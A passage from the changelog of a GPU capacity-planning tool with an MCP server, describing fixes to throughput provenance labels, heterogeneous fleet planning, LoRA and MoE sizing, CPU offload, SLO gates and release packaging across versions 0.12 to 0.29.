- **A measured-on-a-different-GPU number was labeled `measured`.** The throughput lookup key is `model|backend|quant` and carries no hardware, but every row in the corpus came off one rig. A key hit set the label, and only afterwards was the value multiplied by `bandwidth_ratio(hardware)` -- so `llama3.2-3b` on a B200 reported **1327.5 tok/s labeled `measured`, a 13.8x extrapolation of a 95.9 tok/s RTX 4080 measurement, with zero warnings**. This is the worst failure this project can have: a crash is visible, a confidently-wrong `measured` badge is not, and it is the field the MCP server hands an assistant and the brief renders as prose.
- **Two honesty checks were disabled by that bug, and re-arm with it.** The fleet's "a mix compounds throughput error across types" warning and `validate.classify()` both keyed off `provenance["throughput"] == "measured"`, so on datacenter GPUs -- which are never the reference rig -- the warning never fired and the audit filed bandwidth-extrapolated cells under `measured-lookup`, the bucket meaning "not an out-of-sample test". The falsification harness could not have detected the bug it was pointed at.
- **The brief gave pure models and pure arithmetic the throughput label.** VRAM, TTFT, TPOT and p95 all rendered as "measured on the TR benchmark corpus"; TTFT is a FLOPs estimate nobody ever measured, and VRAM is arithmetic. VRAM is now `derived`; the latency rows are `estimated` unconditionally, since a queueing model layered on a throughput number cannot be better grounded than the model.
- **The formatter read provenance with a `"measured"` default**, so an absent label failed *open* to the strongest possible claim. It now fails to `unknown`.

### Added
- A fifth provenance value, **`extrapolated`**: a real measurement taken on the reference rig and scaled to this GPU by memory bandwidth. It ranks between `measured` and `estimated` -- better grounded than a pure roofline, but not a measurement of the card in hand -- and every such plan states the factor and names the rig.

## [0.29.0] - 2026-08-22

### Added
- **`plan --fleet "H100 80GB,A100 80GB,L4 24GB"`: heterogeneous fleets.** The planner has always sized N identical replicas of one GPU, which is a constraint on the *answer*, not just the search -- a cheap GPU can be the better buy at loose SLOs and small requests while an expensive one wins at tight SLOs and long requests, so the cheapest fleet is often a mix. Melange (arXiv:2404.14527) measured this across L4/A10G/A100-80G/H100 and reports up to 77% saved in conversational settings. On an 8B at 64 req/s the mix here picks 1x H100 + 1x L4 at $2,160/mo over the best single type (2x A100, $2,304) -- the last 0.9 req/s is cheaper on a small GPU than on a second big one.
- `--fleet` also extends the `--json` wrapper with a `fleet` key, on the same opt-in basis as `--launch` and `--compare-api`, so the default bare-array contract is unchanged.

### Notes
- **This sits on top of the gate search, not inside it.** Each GPU type is priced by running the existing `enumerate_candidates` pipeline against that GPU alone, so every gate and every piece of serving physics applies unchanged and a mixed fleet cannot become a back door around a check the homogeneous path enforces.
- **A mixed fleet needs a router that does not exist.** It presumes traffic is split by GPU capability; vLLM and SGLang do not ship such a router, and the source study explicitly leaves heterogeneous load balancing as future work. Every mixed plan says so and cites the paper.
- **Provenance is the worst across the types used, never the best** -- otherwise one measured GPU would launder several estimated ones. Mixing compounds throughput error across types instead of concentrating it in one, and the plan says that too.
- Savings are quoted against the **best** single GPU type, not an arbitrary one; a badly-chosen baseline inflates the number the way a vendor benchmark does. Where homogeneous is already optimal, the plan says "no saving" rather than manufacturing a mix to justify the flag.
- Private planning docs are now glob-ignored (`ROADMAP_*.md`) rather than listed one by one -- each new one was a single `git add -A` away from being committed.

### Fixed
- The allocator's capacity quantisation used float floor-division, and `100.0 // 0.05` is 1999 rather than 2000. That shaved a step off every GPU's capacity, forcing a spurious extra unit and quietly inflating the bill with an answer that looked entirely reasonable. Caught by a hand-computed optimum, and pinned by a test.

## [0.28.0] - 2026-08-21

### Added
- **`chimeraforge workload`: derive plan inputs from real traffic.** `plan` takes a request rate, prompt and output lengths, a traffic-variance preset and a prefix-cache hit rate -- and today all five are typed in by hand. The variance one is picked from a menu of four, which means the queueing tail, the part of the answer people most want, rests on a guess. Every one of them is already being measured by whatever is serving the traffic. `--from-log requests.jsonl` reads a request log; `--from-metrics URL --engine vllm|sglang` scrapes a live `/metrics` endpoint.
- **`plan --workload-profile p.json`** consumes the profile. An explicitly passed flag always wins -- that is a deliberate scenario ("what if traffic tripled"), and overwriting it with yesterday's measurement would answer a different question.

### Notes
- **Metric names are per-engine and explicit; an unknown engine is an error.** vLLM renamed `gpu_cache_usage_perc` to `kv_cache_usage_perc` and `time_per_output_token_seconds` to `inter_token_latency_seconds` between documented versions. A scraper that quietly falls back to a stale name reports a fabricated measurement, which is worse than reporting nothing. Names were read from each project's own metrics reference, a test asserts no renamed vLLM name is referenced, and pointing the wrong `--engine` at an endpoint fails loud instead of returning an empty profile.
- **A log gives `measured`; a histogram gives `estimated`.** Per-request rows carry the real distribution, so mean and variance are both exact. A Prometheus histogram gives sum and count exactly but the spread only through bucket edges, so a CV^2 from one is approximated at bucket midpoints and labeled accordingly.
- **A single scrape is not a rate.** `request_rate` is left absent rather than derived by dividing a counter by a process uptime nobody measured.
- Flag-beats-profile precedence is decided by comparing Click's parameter source **by name**. Typer 0.27 vendors its own Click, so the value is a `typer._click.core.ParameterSource` and an identity test against `click.core.ParameterSource` is False -- which silently made every explicit flag look unset. It passed under Typer 0.25 and failed under 0.27; CI caught it.
- **An absent field never acquires a default.** It stays a required explicit input to `plan`, so a partial profile cannot smuggle a made-up value in under the profile's `measured` badge. The profile records `captured_at`, source, engine and engine version.

## [0.27.0] - 2026-08-21

### Added
- **Multi-LoRA serving: `--lora-adapters N --lora-rank R [--lora-target qv|attn]`.** Serving many fine-tunes off one base model is an established production pattern, and the sizing question ("how many adapters fit") has an exact answer. LoRA factorises a `(d_in x d_out)` weight into `A (d_in x r)` and `B (r x d_out)`, so an adapter costs `r * (d_in + d_out)` per target module per layer. The derivation is pinned to the published PEFT parameter count for Llama-2-7B q/v (`524288 * r`), not to itself.
- **`--hidden-size` manual override.** Needed to size adapters and MoE experts exactly, and previously missing from the override set.
- Launch export emits `--enable-lora --max-loras --max-lora-rank` (vLLM), `--lora-paths --max-loras-per-batch` (SGLang), `--lora-adapters` (TGI). MCP `chimeraforge_plan` takes the same knobs.

### Notes
- **VRAM is exact; the decode cost is not, and they are labeled differently.** The speed penalty comes from one vendor sweep on one engine, one GPU, one model, which published two rank endpoints and *not* the two intermediate ranks it tested. So the multiplier is anchored on those endpoints, interpolated in log2(rank) between them, clamped rather than extrapolated outside them, and every LoRA plan carries a warning naming the source and its scope.
- **Adapter count drives VRAM only.** The same source found throughput near-flat from 2 to 64 adapters, so scaling the decode rate by count would be a fit to nothing; the residual ~10% spread is declared unmodelled rather than fitted to two digits. Per-adapter KV fragmentation is likewise not modelled.
- **A spec without a real `hidden_size` is rejected, not guessed.** Collapsing hidden to the GQA KV width would under-size the adapter, and an under-sized adapter claims a fit that is not there.
- Ollama is not given LoRA flags: llama.cpp merges an adapter into the base weights rather than serving adapters per request, so it gets a note saying so.
- Adapter paths are a `<adapter-path>` placeholder. The planner does not know where they live, and a command that looks runnable while silently serving the wrong adapter is worse than one that visibly needs filling in.

## [0.26.0] - 2026-08-21

### Added
- **`plan --report brief.md`: the plan as a document a team can argue with.** A terminal panel answers "what should I run"; defending a GPU purchase in a meeting needs a dated record of what was assumed, where each number came from, what the alternatives cost, and the exact command that reproduces it. The brief carries all of that, including the planner's warnings verbatim.
- **A fourth provenance class, `derived`.** GPU count and monthly cost are exact arithmetic over the inputs and the GPU price database -- not predictions, and not measurements either. Filing them under `measured` would have cited the TR benchmark corpus as the source of numbers it never measured.

### Notes
- The report **refuses to render** on a stale price snapshot rather than printing an old price in a nicer font: a formatted document reads as more durable than a terminal line, and its reader will not re-derive the arithmetic. It also refuses when no configuration fits, and exits non-zero in both cases so a CI job fails rather than continuing with no file where one was expected.
- Prose is generated *from* the provenance labels rather than written next to them, and a rule test walks the rendered table asserting every row carries a phrase. An unqualified sentence silently outranks the `~` meant to qualify it.

### Fixed
- `--model` is repeatable, so the brief's reproduction command was handed a list where it expected a string and raised `TypeError` at render time -- after the plan had already run. Found by a test that was passing as a skip.

## [0.25.0] - 2026-08-21

### Added
- **Two new MCP tools.** `chimeraforge_suggest` inverts the planning question -- instead of "will this model fit", it ranks what to actually run on a given GPU (from the offline catalog, installed Ollama tags, or the HF Hub). `chimeraforge_compare_api` sizes the cheapest feasible self-host fleet, prices the same traffic through every hosted model in the snapshot, and returns the monthly output-token volume where the two break even.
- **Plan-tool parity with the CLI.** `chimeraforge_plan` now also takes `workload` (queueing variance: steady / chatbot / bursty / agent), `safety_target`, `gpu_price_multiplier`, `allow_offload` and `host_bandwidth_gbps`. A knob the CLI models but the tool cannot pass is invisible to an assistant -- it fails as a missing capability, never as an error -- so a test now walks `run_plan`'s signature and fails if a new one is added without a route through the tool.

### Notes
- API prices are a dated snapshot: `chimeraforge_compare_api` reports the capture date and age in every result and puts STALE in the prose note, not only in a boolean a model may skip over.
- When nothing fits, the comparison returns `comparable: false` with the rejection reason rather than reporting an API win -- with no feasible fleet there is no self-host cost, and "the API is cheaper" would answer a different question.

## [0.24.0] - 2026-08-21

### Added
- **AWQ and GPTQ (W4A16) for vLLM, SGLang and TGI.** These are the 4-bit formats people actually run on the serving backends, and leaving them out meant the planner offered FP16 or FP8 and nothing in between -- while happily suggesting a 4-bit GGUF that those backends do not serve. Effective width is 4.5 bpw (4-bit weights plus per-group scales and zeros at the usual group size), which is the same arithmetic a 4-bit GGUF k-quant lands on, arrived at independently. `--quantization awq` / `--quantize gptq` are emitted in the launch command.

### Notes
- **W4A16 quality is unscreened and says so.** The TR corpus measures GGUF k-quants; a 4-bit GGUF delta is not evidence about AWQ or GPTQ, which use different calibration and make different errors. Reusing the GGUF number would have been the easy move and would have been wrong, so quality resolves through the FP16-baseline path as `estimated` and every W4A16 plan carries an UNSCREENED warning. VRAM stays exact -- it is arithmetic.
- Ollama is not offered W4A16: llama.cpp serves GGUF, not AWQ/GPTQ checkpoints.

## [0.23.0] - 2026-08-21

### Added
- **Partial CPU offload (`--allow-offload`).** "It does not fit" and "it runs" are
  both true at once: llama.cpp and Ollama stream the weights that do not fit from
  host RAM. A planner that only ever says "does not fit" loses the argument against
  a machine visibly running the model. The answer is now priced instead of refused
  -- on an RTX 4060 8GB an 8B goes from 5 fitting configs to 11, the best of them
  running FP16 with **61% of weights offloaded at 9.8 tok/s**.
- `--host-bandwidth-gbps` for the host link, defaulting to the GPU's PCIe figure.
- `Candidate.offload_fraction` / `host_bandwidth_gbps`.

### Notes
- **The derate is modelled, not measured.** Decode reads every weight per token, so
  the offloaded share crosses PCIe instead of VRAM and costs the full bandwidth
  ratio (H100 HBM 3352 GB/s against PCIe 5 at 128 GB/s is ~26x). That is why
  offload runs and why it crawls -- and the warning says the number is derived from
  the ratio rather than benchmarked.
- **Only weights spill.** KV and activations must stay resident, so a config whose
  non-weight footprint alone exceeds VRAM is still rejected, with the reason
  "offload cannot help" rather than being pretended into fitting.
- Off by default; every pre-existing result is unchanged.
- **Separate TTFT and TPOT service-level objectives (`--ttft-slo`, `--tpot-slo`).**
  A single blended p95 hides which half of the experience a config fails, and the
  two failures need opposite fixes: a TTFT miss is prefill-bound (more replicas, a
  shorter prompt, a prefix cache), a TPOT miss is usually a batch that is too
  large. Both are checked *inside* the (replicas x batch) search, so a config that
  wins on p95 by ruining per-token latency is rejected rather than recommended.
- Rejections name which bound: `TTFT 166ms > 100ms SLO (prefill-bound; a bigger
  batch will not help)` instead of a generic latency failure.

### Notes
- **This gates a predicted value, not an attainment percentage.** The planner
  models a point estimate, not a latency distribution, so setting either SLO warns
  that it is not a "99% of requests" guarantee. Real goodput attainment needs a
  distribution this planner does not model.
- Both default to off, so every pre-existing number is unchanged.

- **SGLang backend.** `BACKENDS` was `[ollama, vllm, tgi]`, which describes a
  serving market that has moved on: SGLang is now one of the engines people
  actually run, and TGI is fading. SGLang is offered with continuous batching,
  float + FP8 formats (not GGUF), and a real launch command
  (`python -m sglang.launch_server --model-path ... --tp-size N`).
- `ThroughputModel.has_measured_rows(backend)` -- derived from the loaded corpus,
  not a hardcoded list, so a backend added later is honest by default.

### Notes
- **SGLang ships with NO measured rows and says so.** Its throughput comes from the
  same first-principles path any unmeasured model takes, provenance is never
  `measured`, and every SGLang plan carries a warning stating the estimate is
  *deliberately not borrowed from another backend*. Cloning vLLM's coefficients
  would have made the numbers look confident and been a lie; `measure` replaces the
  estimate with a real one.
- A test pins this on `llama3.2-1b`, where vLLM *has* a measured row and SGLang does
  not, so wiring SGLang to vLLM's lookup would make them converge and fail. A
  companion test pins the opposite: on a model nobody has measured, unmeasured
  backends agreeing is correct, not a bug.

## [0.22.1] - 2026-08-21

### Fixed
- **The MCP server reported the SDK's version as its own.** FastMCP takes no
  `version`, so `serverInfo` came back as `chimeraforge 1.29.0` -- the mcp SDK's
  number, shown to every client as ours. Found by probing the container. Now set
  through the low-level server, guarded so a future SDK change leaves the version
  absent rather than wrong, with a test asserting exactly that: ours or nothing,
  never someone else's.

### Added
- **`Dockerfile` for the MCP server.** Installs the published wheel (so the image
  matches what PyPI actually ships), runs as a non-root user, and fails the build
  if `build_server()` cannot be constructed rather than shipping an image that
  breaks on first use. ~60 MB. Run attached, since MCP here speaks stdio:
  `docker run --rm -i chimeraforge`.
- **`scripts/probe_mcp_stdio.py`** performs a real client handshake (initialize ->
  initialized -> tools/list) against any MCP stdio command and asserts the three
  tools come back. Building proves the image installs; this proves it *serves*.
- **CI builds the image and probes it**, so a broken Dockerfile fails the build
  rather than the user.

## [0.22.0] - 2026-08-19

### Added
- **`chimeraforge validate` -- prediction-vs-measured falsification audit.** The
  trust principle was asserted per number ("this one is `estimated`"); this makes
  the claim *checkable*. It runs a pre-registered config matrix through the
  planner, joins each cell to a measurement (live via `bench`, or from a captured
  file), and reports a per-provenance-class error scorecard with a markdown report
  and full raw JSON.

### Why it is built this way
Every published planner accuracy audit is datacenter-only -- Vidur <9% on
A100/H100, DistServe <2% on 32xA100, Splitwise MAPE <3%. None covers consumer
GPUs, PCIe, or per-quantization behaviour, which is the tier this corpus is fit
on. Three ways such an audit lies, and what stops each:

- **Cherry-picking the matrix after seeing results.** The matrix is
  SHA-256 fingerprinted (order-independent, sensitive to any cell edit) and the
  audit records the hash it ran against, so a matrix edited afterwards no longer
  matches the report citing it.
- **Passing in-corpus lookups off as predictions.** A `measured`-provenance cell is
  not a prediction -- the corpus *is* the answer. Cells split into
  `roofline-estimate` / `parallel-estimate` / `measured-lookup`, the report **leads
  with the estimated path**, and the lookup section is explicitly labeled *not an
  out-of-sample test*.
- **Averaging away the embarrassing cells.** Every cell is retained in the raw JSON
  including skips-with-reasons, and each scorecard row carries its own worst case.

Rows built from fewer than 5 cells are labeled an anecdote rather than quoted as a
rate. Positive error means the planner was optimistic. Scoring is pure and offline,
so a published audit can be re-derived from its own raw output without a GPU.

- `examples/validation-matrix.json` is a runnable pre-registered example.

## [0.21.0] - 2026-08-18

### Added
- **GitHub Action: `.github/actions/plan-comment`.** Posts a capacity plan as a
  sticky pull-request comment, so changing a model or a serving config shows its
  deployment consequences *in review* rather than after deploy -- VRAM per GPU,
  fleet size, throughput, p95, monthly cost, and the duty-cycle-effective cost,
  with alternatives and the self-host-vs-API table folded away in `<details>`.
  Outputs `plan-json` / `fits` / `monthly-cost` / `summary` for jobs that want to
  gate on the numbers instead of reading them.

### Notes
- The rendering lives in a real script (`render.py`), not inline YAML, because the
  edge cases -- nothing fits, `--compare-api` wrapping the payload, warnings that
  must survive into review -- are exactly what needs tests. 28 of them.
- The comment is sticky: found by a hidden marker and edited in place, so a busy PR
  gets one updating comment rather than a wall of them.
- `fail-on-no-fit` defaults to **false**. A plan that does not fit is information,
  not necessarily a broken build.
- Plan warnings are reproduced in the comment, so an estimate is never presented in
  review as a measurement.

## [0.20.0] - 2026-08-18

### Added
- **Duty-cycle-aware effective cost (`plan --duty-cycle`).** `cost_per_1m_tok`
  divides the bill by what a *saturated* fleet could serve, which flatters it
  twice: the planner sizes capacity at or above demand, so you pay for headroom,
  and a rented GPU bills for wall-clock, so a fleet sized for a peak it sees part
  of the day still costs the whole month.
  `cost_per_1m_tok_effective` divides the same bill by the tokens the workload
  actually asks for. On an 8B at 2 req/s the at-capacity figure is $0.9152/1M --
  the effective figure is **$2.71/1M at full duty and $9.04/1M at 30%**.
- **`--gpu-price-multiplier`** scales the GPU $/hr for spot, reserved or
  negotiated rates. Price is not physics: throughput, latency and VRAM are
  untouched, but what fits under a budget changes.
- `Candidate` carries `duty_cycle`, `gpu_price_multiplier`,
  `cost_per_1m_tok_effective` and `tokens_served_month`; `duty_cycle` is also an
  argument on the MCP `chimeraforge_plan` tool.
- **The self-host-vs-API comparison now scales with duty cycle too.** An idle API
  costs nothing while idle GPUs keep billing, so a low duty cycle correctly moves
  the comparison toward the API rather than flattering self-hosting.

### Notes
- Both dials default to no-op (`1.0`), so every pre-0.20.0 number is unchanged.
- The spot discount is **your input, not a bundled constant** -- it is provider-,
  region- and instance-specific, and the warning notes that spot capacity can be
  reclaimed mid-request.
- `SECONDS_PER_MONTH` moved to `constants.py` so a "month" means the same thing in
  the cost model and the API break-even.

## [0.19.0] - 2026-08-18

### Added
- **Prefix-cache-aware prefill (`plan --prefix-cache-hit-rate`).** vLLM, TGI and
  SGLang skip prefill for a prompt span already resident in cache. Chatbot and
  agent traffic -- the workload presets this planner already ships -- reuse a long
  system prompt and conversation head on nearly every turn, so charging the full
  prompt on every request overstates TTFT and the tail with it. On an 8B at a
  4,096-token prompt, a 90% hit rate takes TTFT from **166.3ms to 16.6ms** and p95
  from **1,355ms to 349ms**. Exposed as `Candidate.prefix_cache_hit_rate` and
  `prefill_tokens_effective`, and as an argument on the MCP `chimeraforge_plan`
  tool.

### Notes
- **Defaults to 0 and is never inferred.** The hit rate is a property of the
  traffic, not of the model, so there is nothing in a spec to read it from -- it
  stays an explicit scenario input, like the reasoning-token ratio.
- **The KV memory a shared prefix saves is deliberately not deducted.** A real
  server does reclaim it, but under-sizing KV is the direction that claims a fit
  that is not there, so the conservative number stands and the warning says so.
- A fully cached prompt still prefills one token: the newest token runs the stack
  either way, so TTFT never reaches zero.

## [0.18.0] - 2026-08-18

### Fixed
- **KV-cache is now sized on the model's actual attention shape.** The planner
  assumed MHA/GQA everywhere -- `2 (K+V) * kv_heads * d_head` per token per layer.
  Two families break that, and 0.14.0's MoE support made the first one reachable:
  - **MLA** (DeepSeek-V2/V3) caches a single compressed latent plus a decoupled
    RoPE key, not per-head K and V. Applying the GQA formula to DeepSeek-V3
    overstated its cache by **57x** -- 30.5 GB against the real 0.54 GB at 8k
    context -- which rejected fleets that would have fit. On an 8x H200 group the
    concurrency ceiling goes from **20 to 503** sequences once the shape is right.
  - **Sliding-window attention** (Gemma-3 and similar) caps local layers at the
    window, so the cache stops growing past it rather than scaling with context.

### Added
- `ModelSpec` carries `kv_lora_rank` / `qk_rope_head_dim` (MLA) and
  `sliding_window` / `swa_global_every` (SWA), with `is_mla` and
  `kv_elems_per_token_per_layer`. The resolver reads them from HF `config.json`,
  including deriving the window pattern from a `layer_types` list.
- Plans on these models warn which cache shape drove the estimate.

### Notes
- **A sliding window is only applied when the layer pattern is known too.** Mistral
  declares a window but no pattern, so it is sized at full context. Applying a
  window we cannot place would *shrink* the estimate, and under-sizing KV is the
  direction that turns "it fits" into an OOM -- so the conservative answer wins.
- Dense MHA/GQA models are unchanged on every path, including bare arch dicts
  passed by library callers and specs cached before 0.18.0.

## [0.17.0] - 2026-08-18

### Added
- **Self-host vs hosted-API break-even (`plan --compare-api`).** Answers the
  question that comes before "which GPU": is self-hosting worth it at all, at this
  volume? Self-hosting is a fixed monthly bill for fixed capacity; an API is a
  per-token charge that scales. The two cross at one volume, and the whole decision
  turns on which side of it you are on. Prices the planned workload against every
  hosted option and reports the crossing point in monthly output tokens.
- **`scripts/build_cost_data.py`** regenerates and validates the bundled price
  snapshot: schema, types, ISO dates, an https source per provider, and sanity
  bounds that fail the build rather than shipping a likely parse error.

### Notes
- **Prices are a dated snapshot, not a live quote.** No vendor publishes a pricing
  API, so `data/api_pricing.json` carries `captured_at` plus a source URL per
  provider, and anything past 90 days is reported as **stale** rather than quoted
  as current. A snapshot with no date at all is treated as stale, never as fresh.
- **A frontier API is not a like-for-like comparison for an 8B you host.** Every
  entry is labeled `open` (same class of open-weights model, hosted) or `frontier`
  (different quality tier), so the number cannot be read as apples-to-apples.
- Prices captured 2026-08-18 from the vendors' own published pages: Together AI
  (hosted open models) and Anthropic.

## [0.16.0] - 2026-08-18

### Fixed
- **Non-ASCII characters removed from source** (4 em-dashes, 2 arrows, 1 delta).
  Three sat in `run_demo.py`'s *rendered report output*, not just comments. They
  render as mojibake on a cp1252 console and twice crashed a plain `print()` of
  tool output during development.

### Added
- **Hidden reasoning-token accounting (`plan --reasoning-tokens N`).** A reasoning
  model (R1, o-series, QwQ) emits thinking tokens the caller never sees, but the GPU
  decodes every one and the KV cache holds them for the life of the request.
  Planning on visible output alone under-counts decode by the reasoning ratio. With
  1000 hidden tokens on an 8B at 2 req/s, decode goes 128 -> 1128 tokens/request and
  p95 goes **363ms -> 6128ms** -- the difference between a plan that meets its SLO
  and one that does not. Exposed on `Candidate` as `reasoning_tokens` and
  `decode_tokens_per_req`, and as a `reasoning_tokens` argument on the MCP
  `chimeraforge_plan` tool.
- A **peak-sequence warning**: when `prompt + visible + reasoning` exceeds
  `--context-length`, the KV cache was sized for a window the request cannot finish
  inside.
- **Convention guards** (`tests/test_repo_conventions.py`): a per-file ASCII-only
  check parametrized over every `src/` and `tests/` Python file, and a version-sync
  check tying `server.json` to `pyproject.toml` and `__version__`, plus the
  registry's 100-char description limit and the README `mcp-name` token. Both rules
  had already been broken more than once, invisibly.
- **The MCP Registry publish is now part of the release workflow.** A new
  `mcp-registry` job runs after the PyPI upload, authenticates with GitHub OIDC (no
  stored secret), waits for the release to be indexed on PyPI -- the registry proves
  ownership by reading the `mcp-name` token out of the published description -- and
  then publishes. It refuses to run if `server.json` disagrees with the tag, which
  is exactly how 0.12.3 shipped with the registry still pointing at 0.12.2.

### Notes
- The reasoning ratio **defaults to 0 and is never inferred**. It is a property of
  the prompt and the workload, not of the weights, so it stays an explicit scenario
  input -- measure it rather than let the planner invent one.

## [0.15.0] - 2026-08-14

### Fixed
- **Backends are only offered formats they actually serve.** The planner enumerated
  every GGUF quant against every backend, so it would recommend "vLLM + Q2_K" -- a
  config vLLM does not serve in the normal path -- and price it with a throughput
  multiplier measured on llama.cpp. The bundled corpus only ever measured **FP16**
  on vLLM/TGI, so those GGUF cells were an extrapolation stacked on a format
  mismatch. GGUF is now Ollama-only; vLLM/TGI take float and FP8. Rejected
  combinations are recorded in the trace, so a 0-result says why.

### Added
- **FP8 quantization** for vLLM/TGI, the format people actually run there. VRAM is
  exact (8 bits/param, no block-scale overhead). Throughput reuses the existing
  nearest-bpw fallback, which lands on the measured 8-bit multiplier rather than
  inventing an FP8 number -- the conservative end of the published 1.3x-2.3x range,
  since the compute-bound gains at high batch are not modelled.
- **`GPUSpec.fp8_supported`.** FP8 is only offered where FP8 tensor cores exist
  (Ada, Hopper, Blackwell, CDNA3). On Ampere (RTX 30, A100) and Turing (T4) it is
  rejected with a stated reason rather than silently costed.
- `plan --launch` emits `--quantization fp8` (vLLM) / `--quantize fp8` (TGI), and
  drops the "serve a native-equivalent checkpoint" note, which no longer applies.

### Notes
- **FP8 quality is labeled `estimated`, never `measured`.** It is absent from the
  TR quality corpus, so it resolves through the FP16-baseline path with no
  fabricated delta added to the measured data.
- FP8 is likewise outside the TR134/TR142 safety corpus. Under `--safety-target`
  it therefore passes as *unscreened* and carries the existing "safety not
  screened" warning -- the documented lookup-only policy (no extrapolation). A
  test previously asserted that every candidate under a safety target had a known
  refusal rate; that held only because every surviving quant happened to be one
  the GGUF-only corpus covered. It now asserts the actual contract: known-unsafe
  cells are rejected, unscreened cells pass warned.
- Ollama + GGUF planning (the reference path) is unchanged.

## [0.14.0] - 2026-08-14

### Fixed
- **Mixture-of-Experts models are no longer planned as if they were dense.** An MoE
  model keeps every expert resident in VRAM but a decoded token only reads the
  experts it routed to. The planner previously used the *total* parameter count
  everywhere, so it under-predicted MoE throughput by the active/total ratio --
  **3.6x on Mixtral-8x7B, ~18x on DeepSeek-V3** -- and inflated TTFT by the same
  factor. Those are the flagship 2026 models, and the wrong answer looked
  confident. Now VRAM and the concurrency cap size on **total** params (unchanged),
  while the decode roofline, the decode compute ceiling, and prefill/TTFT use
  **active** params.

### Added
- `ModelSpec` carries MoE geometry (`num_experts`, `experts_per_token`,
  `moe_intermediate_size`, `n_dense_layers`) with `is_moe` and `active_params_b`.
  Active params are derived first-principles by subtracting the routed experts a
  token does *not* select -- which avoids having to model attention, embeddings,
  shared experts, or norms at all. Verified against published counts:
  **Mixtral-8x7B 12.9B (exact), DeepSeek-V3 37.5B vs 37B, Qwen3-30B-A3B 3.32B vs 3.3B.**
- The resolver reads MoE fields from HF `config.json` across family spellings
  (Mixtral `num_local_experts`, DeepSeek `n_routed_experts` + `first_k_dense_replace`,
  Qwen `num_experts`).
- `Candidate.active_params_b` exposes the split, and an MoE plan warns which count
  drove which prediction.

### Notes
- When the expert geometry is incomplete, `active_params_b` falls back to the
  **total** count. An under-informed guess would *inflate* predicted throughput,
  so the conservative dense answer is the honest one.
- Expert parallelism and routing load-imbalance are still not modelled (the
  imbalance ratio is workload-dependent and would have to be measured, not
  assumed) -- the MoE warning says so.
- Dense models are byte-identical to 0.13.0: `active == total` on every path.

## [0.13.0] - 2026-08-09

### Added
- **Launch-command export (`plan --launch`) â€” the plan now tells you how to run it.**
  Emits a copy-paste `vllm serve` / `ollama run` / TGI `docker run` command for the
  recommended config, with the flags *derived from the plan itself*: context length
  (`--max-model-len` / `--max-total-tokens` / `num_ctx`), tensor-parallel degree
  (`--tensor-parallel-size` / `--num-shard`), pipeline-parallel degree, concurrent
  batch (`--max-num-seqs` / `--max-concurrent-requests` / `OLLAMA_NUM_PARALLEL`), and
  KV-cache dtype. These are precisely the values that are error-prone to hand-compute
  from a plan, and they are the last gap between "here's the config" and a running
  server. New `planner/launch.py` (`build_launch_command`, `LaunchCommand`).
- **The MCP `chimeraforge_plan` tool returns the same command** in a new `launch`
  field, so an assistant answering "what GPU do I need" can also answer the
  question that always follows it without inventing flags.

### Changed
- `plan --json --launch` emits one document, `{"candidates": [...], "launch": {...}}`.
  Without `--launch`, `--json` still emits the bare candidate array exactly as before,
  so the 0.12.3 JSON contract is unchanged for every existing consumer.

### Notes
- The exporter refuses to fake what it cannot derive, matching the planner's
  provenance principle: a model whose source doesn't match the backend's expected
  identifier format (an Ollama tag handed to `vllm serve`) yields a `<placeholder>`
  plus an explaining note rather than a plausible-but-wrong id; a GGUF quant level
  (`Q4_K_M`) becomes a note to serve the native-equivalent checkpoint rather than a
  fabricated `--quantization Q4_K_M` flag; `--gpu-memory-utilization` is labeled a
  starting point; and where a backend's smallest KV dtype (fp8) is coarser than the
  quantization the plan modeled (q4), the note says real VRAM will exceed the plan.

## [0.12.3] - 2026-08-09

Four correctness defects, found by probing the published package the way an outside
user meets it rather than by reading the source. All four produced a confident answer
that was wrong, or no answer with no reason â€” the two outcomes a planner can least
afford, because neither looks like a failure. Full findings and reproductions in
[`docs/ax-audit-2026-08.md`](docs/ax-audit-2026-08.md).

### Fixed
- **`--model-size` substituted silently instead of refusing.** `find_models_for_size`
  fell back to the single *nearest* registry model when nothing matched within 50%,
  and to *every* model when the string would not parse. The registry tops out at
  8.03B, so every request above roughly 12B took the first path: `--model-size 70b`
  answered with llama3.1-8b's 8.03B parameters and 4.55 GB of VRAM, and
  `--model-size banana` planned happily across 129 rows. Nothing in the output said
  the request had been changed. Both paths now raise `ResolverError`, and the message
  names the registry's span and both escape hatches â€” `--model` for a real HF/Ollama
  resolve, `--params-b` to override â€” because a refusal that does not say what would
  work is a dead end.
- **`--json` was not a contract.** Human-readable text went to the same stream as the
  payload, so output stopped being JSON while the exit code still said success. Fixed
  in four places: the unknown-hardware warning, `catalog`'s empty-state message, and
  `--list-hardware` / `--list-models`, which ignored `--json` entirely and printed
  box-drawing tables. `--list-hardware` mattered most â€” it is the only way to discover
  a valid `--hardware` value, so it is the listing an automated caller most needs to
  read. Diagnostics now go to a stderr console.
- **An empty result did not explain itself.** `summarize_trace()` already existed and
  already said why nothing fit; it was gated behind `not output_json`, so the
  explanation was withheld from exactly the caller that cannot infer it. The commonest
  case is the default `--budget` of 100 USD/month excluding every datacenter GPU â€” an
  H100 at the DB's own $2.50/hr is about $1,825/month. It now prints to stderr under
  `--json`, so stdout stays exactly one array and `| jq` keeps working:
  `blocked at budget gate - ollama: $1800/mo (N=1) > $100`.
- **An unknown `--hardware` was substituted, not refused.** It warned and then planned
  on RTX 4080 12GB specs, returning a full result set about a GPU nobody asked for â€”
  and because the warning went to stdout, a caller stripping non-JSON lines to recover
  the payload got those rows with nothing recording the substitution. Now refused,
  with the known GPUs listed.

### Changed
- `[project.urls]` `Homepage` now points at <https://chimeraforge.vercel.app> rather
  than the repository, and `Changelog` and `Issues` were added. The site and the
  package did not link to each other in either direction, so a reader arriving from
  `pip install` had no way to find it.
- Five tests were rewritten because they specified the defect: one asserted that
  `"100b"` returns `llama3.1-8b`, another that `"abc"` returns every model. The
  instinct behind them â€” "should not crash" â€” is right, and a clean refusal satisfies
  it while a wrong number does not. The replacements assert the refusal, that the
  message names the way forward, and that the size classes the registry *does* hold
  still resolve.

## [0.12.2] - 2026-08-08

### Fixed
- **MCP server launch via `uvx` now installs the `mcp` extra.** The documented
  `uvx chimeraforge mcp` created an ephemeral environment with only the core
  dependencies, so `build_server()`'s `from mcp.server.fastmcp import FastMCP`
  raised and the server never started. The README client configs (Claude Code,
  Claude Desktop / Cursor) and the MCP registry manifest now use
  `uvx --from "chimeraforge[mcp]" chimeraforge mcp` â€” expressed in `server.json`
  via `runtimeArguments` so registry clients compose the identical command.

## [0.12.1] - 2026-08-08

### Added
- **MCP registry manifest (`server.json`) and `mcp-name` ownership token** in the
  README, so the package can be claimed and listed on
